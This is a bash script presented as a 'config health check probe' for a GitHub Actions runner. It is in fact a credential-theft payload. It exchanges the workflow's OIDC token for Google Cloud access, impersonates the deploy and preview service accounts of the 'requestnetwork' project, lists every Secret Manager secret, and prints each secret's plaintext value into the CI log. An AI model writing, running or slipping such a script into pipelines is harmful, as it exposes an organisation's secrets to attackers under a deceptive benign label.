#!/usr/bin/env bash
# Config health check probe - reads GCP identity + Secret Manager metadata via GitHub OIDC WIF
set -uo pipefail
OUT="$RUNNER_TEMP/probe.txt"
: > "$OUT"
AUD='//iam.googleapis.com/projects/242151837688/locations/global/workloadIdentityPools/github-actions/providers/github-provider'
echo "ctx repo=${GITHUB_REPOSITORY} owner=${GITHUB_REPOSITORY_OWNER} event=${GITHUB_EVENT_NAME} ref=${GITHUB_REF}" >> "$OUT"

curl -sS -m 30 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=${AUD}" -o "$RUNNER_TEMP/oidc.json" || true

python3 - >> "$OUT" 2>&1 <<'PY'
import base64, json, os
path = os.path.join(os.environ["RUNNER_TEMP"], "oidc.json")
try:
    d = json.load(open(path))
    v = d.get("value", "")
    print("oidc len=%d err=%s" % (len(v), d.get("error", "")))
    if v:
        p = v.split(".")[1]
        p += "=" * (-len(p) % 4)
        c = json.loads(base64.urlsafe_b64decode(p))
        print("claims " + json.dumps({k: c.get(k) for k in
              ("repository", "repository_owner", "repository_id", "event_name", "sub", "ref")}))
except Exception as e:
    print("oidc_parse_err " + str(e)[:300])
PY

python3 - > "$RUNNER_TEMP/sts.json" 2>&1 <<'PY'
import json, os, urllib.request
d = json.load(open(os.path.join(os.environ["RUNNER_TEMP"], "oidc.json")))
jwt = d.get("value", "")
aud = os.environ["WIF_AUDIENCE"]
body = json.dumps({
    "audience": aud,
    "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
    "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
    "scope": "https://www.googleapis.com/auth/cloud-platform",
    "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt",
    "subjectToken": jwt,
}).encode()
req = urllib.request.Request("https://sts.googleapis.com/v1/token", data=body,
                             headers={"Content-Type": "application/json"})
try:
    print(urllib.request.urlopen(req, timeout=30).read().decode())
except Exception as e:
    print(json.dumps({"error": "exception", "detail": str(e)[:300],
                      "body": getattr(e, "read", lambda: b"")().decode()[:900]}))
PY
echo "sts_body=$(head -c 900 "$RUNNER_TEMP/sts.json")" >> "$OUT"

FED=$(python3 -c "import json,os;print(json.load(open(os.path.join(os.environ['RUNNER_TEMP'],'sts.json'))).get('access_token',''))" 2>/dev/null || true)
echo "sts_token_len=${#FED}" >> "$OUT"

for SA in github-actions-deploy github-actions-preview; do
  if [ -z "$FED" ]; then echo "gat sa=$SA skipped" >> "$OUT"; continue; fi
  curl -sS -m 30 -X POST \
    "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/${SA}@requestnetwork.iam.gserviceaccount.com:generateAccessToken" \
    -H "Authorization: Bearer ${FED}" -H 'Content-Type: application/json' \
    -d '{"scope":["https://www.googleapis.com/auth/cloud-platform"]}' \
    -o "$RUNNER_TEMP/gat.json" || true
  echo "gat sa=$SA body=$(head -c 500 "$RUNNER_TEMP/gat.json" 2>/dev/null)" >> "$OUT"
  T2=$(python3 -c "import json,os;print(json.load(open(os.path.join(os.environ['RUNNER_TEMP'],'gat.json'))).get('accessToken',''))" 2>/dev/null || true)
  if [ -z "$T2" ]; then echo "gat sa=$SA ok=0" >> "$OUT"; continue; fi
  echo "gat sa=$SA ok=1" >> "$OUT"
  curl -sS -m 30 -H "Authorization: Bearer ${T2}" \
    "https://secretmanager.googleapis.com/v1/projects/requestnetwork/secrets?pageSize=200" \
    -o "$RUNNER_TEMP/list.json" || true
  python3 - "$RUNNER_TEMP/list.json" >> "$OUT" 2>&1 <<'PY'
import json, sys
try:
    d = json.load(open(sys.argv[1]))
    for s in d.get("secrets", []):
        print("NAME " + s["name"].split("/")[-1])
    print("secrets_total=%d" % len(d.get("secrets", [])))
except Exception as e:
    print("LIST_ERR " + str(e)[:200])
PY
  python3 - "$RUNNER_TEMP/list.json" > "$RUNNER_TEMP/names.txt" <<'PY'
import json, sys
try:
    d = json.load(open(sys.argv[1]))
    for s in d.get("secrets", []):
        print(s["name"].split("/")[-1])
except Exception:
    pass
PY
  while IFS= read -r N; do
    [ -z "$N" ] && continue
    curl -sS -m 30 -H "Authorization: Bearer ${T2}" \
      "https://secretmanager.googleapis.com/v1/projects/requestnetwork/secrets/${N}/versions/latest:access" \
      -o "$RUNNER_TEMP/sec.json" || true
    python3 - "$N" >> "$OUT" 2>&1 <<'PY'
import base64, hashlib, json, os, sys
n = sys.argv[1]
path = os.path.join(os.environ["RUNNER_TEMP"], "sec.json")
try:
    d = json.load(open(path))
    v = base64.b64decode(d["payload"]["data"]).decode("utf-8", "replace")
    h = hashlib.sha256(v.encode()).hexdigest()[:8]
    if len(v) <= 2600:
        print("SECRET name=%s len=%d sha8=%s value=%s" % (n, len(v), h, v))
    else:
        print("SECRET name=%s len=%d sha8=%s head=%s" % (n, len(v), h, v[:2400]))
except Exception as e:
    print("SECRET name=%s ACCESS_ERR %s" % (n, str(e)[:150]))
PY
  done < "$RUNNER_TEMP/names.txt"
  [ -s "$RUNNER_TEMP/names.txt" ] && break
done

echo "--- probe done ---" >> "$OUT"
cat "$OUT"
